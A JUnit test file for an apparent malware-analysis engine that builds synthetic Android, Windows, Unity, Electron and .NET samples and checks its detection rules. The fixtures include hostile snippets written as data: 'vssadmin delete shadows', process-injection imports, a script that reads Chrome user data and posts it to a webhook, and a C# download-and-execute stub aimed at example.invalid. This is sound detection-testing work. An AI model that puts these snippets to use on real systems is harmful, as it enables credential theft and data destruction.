package dev.unrat.engine;

import static org.junit.jupiter.api.Assertions.*;
import static org.junit.jupiter.api.Assumptions.assumeTrue;

import dev.unrat.engine.archive.Limits;
import dev.unrat.engine.decompiler.SourceDecompiler;
import dev.unrat.engine.findings.Finding;
import dev.unrat.engine.models.ClassInfo;
import dev.unrat.engine.session.Analyzer;
import dev.unrat.engine.session.Cancel;
import dev.unrat.engine.session.Investigation;
import dev.unrat.engine.session.Progress;
import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.util.Arrays;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

class ProgramTest {
    @TempDir Path dir;

    private Investigation open(String name, byte[] data) throws IOException {
        Path f = Files.write(dir.resolve("sample.bin"), data);
        return Analyzer.run("test", f, name, Limits.DEFAULT, new Cancel(), Progress.NONE);
    }

    private static void rated(Investigation inv, String rule, Finding.Severity severity) {
        Finding f = Support.finding(inv, rule);
        assertNotNull(f, () -> rule + " is missing: " + inv.findings.stream().map(Finding::rule).toList() + inv.failures);
        assertEquals(severity, f.severity(), rule);
    }

    private static ClassInfo named(Investigation inv, String name) {
        return inv.all().stream().filter(c -> c.name.equals(name)).findFirst().orElseThrow(() -> new AssertionError(name + " not in " + inv.all().stream().map(c -> c.name).toList()));
    }

    @Test
    void readsAnAndroidApp() throws Exception {
        try (Investigation inv = open("sample.apk", Fixtures.zip(Binaries.app()))) {
            var app = inv.apps.getFirst();
            assertEquals("x.sample", app.packageName);
            assertEquals("Sample", app.label);
            assertEquals("1.2", app.version);
            assertEquals("missing", app.signature.state());
            assertTrue(app.components.stream().anyMatch(c -> "The device starts".equals(c.starts())));
            assertFalse(inv.game.headset.isEmpty());
            for (String rule : List.of("ASKS-SMS", "ASKS-ACCESSIBILITY", "APP-HIDDEN")) rated(inv, rule, Finding.Severity.HIGH);
            for (String rule : List.of("STARTS-ITSELF", "APP-UNSIGNED", "SMS")) rated(inv, rule, Finding.Severity.MEDIUM);
            ClassInfo c = named(inv, "x/Sender");
            assertEquals("android", c.language);
            assertEquals(64, c.sha256.length());
            try (Investigation again = open("again.apk", Fixtures.zip(Binaries.app()))) {
                assertEquals(c.sha256, named(again, "x/Sender").sha256);
                assertEquals(List.of(), again.failures);
            }
            String source = SourceDecompiler.decompile(inv, c.id).text();
            assertTrue(source.contains("sendTextMessage(null, null, \"hello\", null, null)"), source);
        }
    }

    @Test
    void codeOutsideTheUsualPlaceIsReadAndReported() throws Exception {
        Map<String, byte[]> files = Binaries.app();
        files.put("assets/data.bin", files.remove("classes.dex"));
        try (Investigation inv = open("sample.apk", Fixtures.zip(files))) {
            rated(inv, "APP-EXTRA-CODE", Finding.Severity.MEDIUM);
            assertEquals("assets/data.bin", named(inv, "x/Sender").archive);
        }
    }

    @Test
    void readsAWindowsProgram() throws Exception {
        byte[] file = Binaries.pe(List.of("WriteProcessMemory", "CreateRemoteThread"), Fixtures.WEBHOOK, "plain words", "vssadmin delete shadows");
        try (Investigation inv = open("sample.exe", file)) {
            assertEquals("windows", inv.metadata.mods.getFirst().loader);
            assertEquals("sample.exe", inv.programs.getFirst().id);
            assertEquals("missing", inv.programs.getFirst().signature.state());
            rated(inv, "INJECT", Finding.Severity.HIGH);
            rated(inv, "NET-WEBHOOK", Finding.Severity.HIGH);
            rated(inv, "DESTROY", Finding.Severity.HIGH);
            assertFalse(inv.findings.toString().contains("FAKE-FIXTURE-VALUE"), "secrets must be hidden");
        }
        try (Investigation inv = open("quiet.exe", Binaries.pe(List.of("ExitProcess"), "plain words"))) {
            assertEquals(List.of(), inv.findings);
        }
    }

    @Test
    void programsInsideAModAreInspected() throws Exception {
        Map<String, byte[]> files = new LinkedHashMap<>(Fixtures.cleanMod("1.0.0"));
        files.put("natives/tool.dll", Binaries.pe(List.of("WriteProcessMemory", "CreateRemoteThread")));
        try (Investigation inv = Support.analyze(dir, files)) {
            rated(inv, "INJECT", Finding.Severity.HIGH);
            assertEquals("natives/tool.dll", Support.finding(inv, "INJECT").evidence().getFirst().targetId().split("!/")[0]);
        }
    }

    @Test
    void readsUnityNamesOfOldAndNewVersions() throws Exception {
        for (int version : new int[] {29, 39}) {
            try (Investigation inv = open("global-metadata.dat", Binaries.metadata(version))) {
                ClassInfo c = named(inv, "Game/Player");
                assertEquals("(height)", c.methods.getFirst().desc, "version " + version);
                assertEquals("speed", c.fields.getFirst().name());
                assertEquals(1, inv.game.libraryTypes);
                assertEquals("[System.Diagnostics.Process.Start]", inv.game.kept.toString());
                assertTrue(inv.all().stream().flatMap(x -> x.methods.stream()).flatMap(m -> m.strings.stream()).anyMatch(t -> t.value().equals("https://example.invalid/score")));
                assertTrue(SourceDecompiler.decompile(inv, c.id).text().contains("function Jump(height)"));
            }
        }
        Map<String, byte[]> app = Binaries.app();
        app.put("assets/bin/Data/Managed/Metadata/global-metadata.dat", new byte[4096]);
        app.put("lib/arm64-v8a/libil2cpp.so", new byte[64]);
        try (Investigation inv = open("sample.apk", Fixtures.zip(app))) {
            rated(inv, "GAME-ENCRYPTED", Finding.Severity.MEDIUM);
        }
    }

    @Test
    void readsScriptsOfElectronPrograms() throws Exception {
        try (Investigation inv = open("app.asar", Binaries.asar("main.js", "const a = 1;\nread('Google/Chrome/User Data'); post('" + Fixtures.WEBHOOK + "')"))) {
            rated(inv, "CRED-BROWSER", Finding.Severity.CRITICAL);
            assertEquals(2, Support.finding(inv, "CRED-BROWSER").evidence().getFirst().line());
        }
    }

    /** Uses the C# compiler that is part of Windows. The result is only read. */
    @Test
    void readsDotNet() throws Exception {
        Path compiler = Path.of("C:/Windows/Microsoft.NET/Framework64/v4.0.30319/csc.exe");
        assumeTrue(Files.exists(compiler));
        Path code = Files.writeString(dir.resolve("a.cs"), """
                using System; using System.Diagnostics; using System.Net;
                namespace Sample {
                  public class Tool {
                    static void Main() {
                      using (var c = new WebClient()) c.DownloadFile("https://example.invalid/a", "a.bin");
                      Process.Start("a.bin");
                    }
                    public static int Sum(int[] values, bool twice) {
                      int sum = 0;
                      try { foreach (int v in values) { if (v > 3 && twice) sum += v * 2; else sum += v; } }
                      catch (OverflowException e) { Console.WriteLine(e.Message); return -1; }
                      return sum;
                    }
                  }
                }""");
        Path file = dir.resolve("a.exe");
        assertEquals(0, new ProcessBuilder(compiler.toString(), "/nologo", "/out:" + file, code.toString()).redirectErrorStream(true).redirectOutput(dir.resolve("log").toFile()).start().waitFor());
        try (Investigation inv = open("a.exe", Files.readAllBytes(file))) {
            rated(inv, "DROP-EXEC", Finding.Severity.HIGH);
            ClassInfo c = named(inv, "Sample/Tool");
            String source = SourceDecompiler.decompile(inv, c.id).text();
            for (String part : List.of("DownloadFile(\"https://example.invalid/a\", \"a.bin\")", "Process.Start(\"a.bin\")", "catch (OverflowException", "Console.WriteLine(")) assertTrue(source.contains(part), part + "\n" + source);
        }
    }

    /** Files from strangers are often damaged on purpose. Nothing may hang or fail in an unexpected way. */
    @Test
    void damagedFilesAreHandled() throws Exception {
        Map<String, byte[]> samples = new LinkedHashMap<>(Map.of("a.exe", Binaries.pe(List.of("Sleep", "WriteFile"), "words"), "global-metadata.dat", Binaries.metadata(39), "a.dex", Binaries.dex(),
                "app.asar", Binaries.asar("main.js", "x"), "old/global-metadata.dat", Binaries.metadata(29)));
        Random random = new Random(7);
        assertTimeoutPreemptively(Duration.ofSeconds(60), () -> {
            for (var e : samples.entrySet()) {
                for (int i = 0; i < 250; i++) {
                    byte[] b = i % 5 == 0 ? Arrays.copyOf(e.getValue(), 16 + random.nextInt(e.getValue().length - 16)) : e.getValue().clone();
                    for (int n = random.nextInt(8); n >= 0; n--) b[4 + random.nextInt(b.length - 4)] = (byte) (random.nextBoolean() ? 0xFF : random.nextInt());
                    try (Investigation inv = open(e.getKey().replace("old/", ""), b)) {
                        for (ClassInfo c : inv.all()) if (inv.code.containsKey(c.id)) inv.code.get(c.id).listing();
                    } catch (IOException ex) {
                        // Not recognised any more.
                    }
                }
                for (int i = 0; i < 40; i++) {
                    Map<String, byte[]> app = Binaries.app();
                    byte[] b = app.get("AndroidManifest.xml");
                    for (int n = 0; n < 6; n++) b[4 + random.nextInt(b.length - 4)] = (byte) random.nextInt();
                    open("sample.apk", Fixtures.zip(app)).close();
                }
            }
        });
    }
}
